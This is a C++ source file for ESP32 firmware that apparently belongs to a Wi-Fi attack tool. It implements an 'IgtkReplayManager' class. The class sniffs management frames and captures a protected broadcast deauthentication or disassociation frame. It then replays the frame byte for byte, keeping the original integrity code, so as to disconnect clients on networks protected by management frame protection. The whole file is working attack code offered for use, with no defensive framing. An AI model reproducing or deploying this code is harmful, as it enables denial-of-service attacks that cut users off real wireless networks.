#include "IgtkReplayManager.hpp"
#include <esp_wifi.h>
#include <cstring>
#include <nvs.h>

using namespace std;

IgtkReplayManager& IgtkReplayManager::GetInstance()
{
    static IgtkReplayManager instance;
    return instance;
}

void IgtkReplayManager::Initialize()
{
    nvs_handle_t nvs_handle;
    esp_err_t err = nvs_open("storage", NVS_READONLY, &nvs_handle);
    if (err == ESP_OK)
    {
        uint8_t passiveFlag = 0;
        if (nvs_get_u8(nvs_handle, "pass_igtk", &passiveFlag) == ESP_OK)
            passiveCapture_.store(passiveFlag > 0);
        nvs_close(nvs_handle);
    }
}

void IgtkReplayManager::SetPassiveCapture(bool enabled)
{
    passiveCapture_.store(enabled);

    nvs_handle_t nvs_handle;
    esp_err_t err = nvs_open("storage", NVS_READWRITE, &nvs_handle);
    if (err == ESP_OK)
    {
        nvs_set_u8(nvs_handle, "pass_igtk", enabled ? 1 : 0);
        nvs_commit(nvs_handle);
        nvs_close(nvs_handle);
    }
}

bool IgtkReplayManager::IsPassiveCaptureEnabled() const
{
    return passiveCapture_.load();
}

void IgtkReplayManager::ProcessManagementFrame(span<const uint8_t> rawFrame)
{
    if (!passiveCapture_.load() || captured_.load()) return;
    if (rawFrame.size() < 24 || rawFrame.size() > kIgtkMaxFrameLen) return;

    uint8_t frameControl0 = rawFrame[0];
    uint8_t frameControl1 = rawFrame[1];

    // Байт 0: биты 2-3 = Type, биты 4-7 = Subtype (версия протокола - биты 0-1, нам не нужны).
    uint8_t typeSubtype = frameControl0 & 0xFC;
    bool isDeauthOrDisassoc = (typeSubtype == 0xC0) || (typeSubtype == 0xA0);
    bool isProtected = (frameControl1 & 0x40) != 0; // бит Protected Frame

    if (!isDeauthOrDisassoc || !isProtected) return;

    static const uint8_t kBroadcast[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
    if (memcmp(rawFrame.data() + 4, kBroadcast, 6) != 0) return; // интересен только broadcast (DA)

    portENTER_CRITICAL_ISR(&captureMux_);
    if (!captured_.load())
    {
        memcpy(capturedFrame_, rawFrame.data(), rawFrame.size());
        capturedLen_ = rawFrame.size();
        memcpy(capturedBssid_.addr, rawFrame.data() + 16, 6);
        captured_.store(true);
        reported_.store(false);
    }
    portEXIT_CRITICAL_ISR(&captureMux_);
}

vector<uint8_t> IgtkReplayManager::GetCapturedFrameBytes() const
{
    if (!captured_.load()) return {};
    return vector<uint8_t>(capturedFrame_, capturedFrame_ + capturedLen_);
}

void IgtkReplayManager::Replay()
{
    if (!captured_.load() || capturedLen_ == 0) return;

    // Повторяем кадр байт-в-байт, включая оригинальный MIC - en_sys_seq=false,
    // чтобы драйвер не трогал поле Sequence Control и не портил остальные байты.
    esp_wifi_80211_tx(WIFI_IF_STA, capturedFrame_, static_cast<int>(capturedLen_), false);
    replaysSent_.fetch_add(1);
}

void IgtkReplayManager::ClearCapture()
{
    captured_.store(false);
    reported_.store(false);
    capturedLen_ = 0;
}
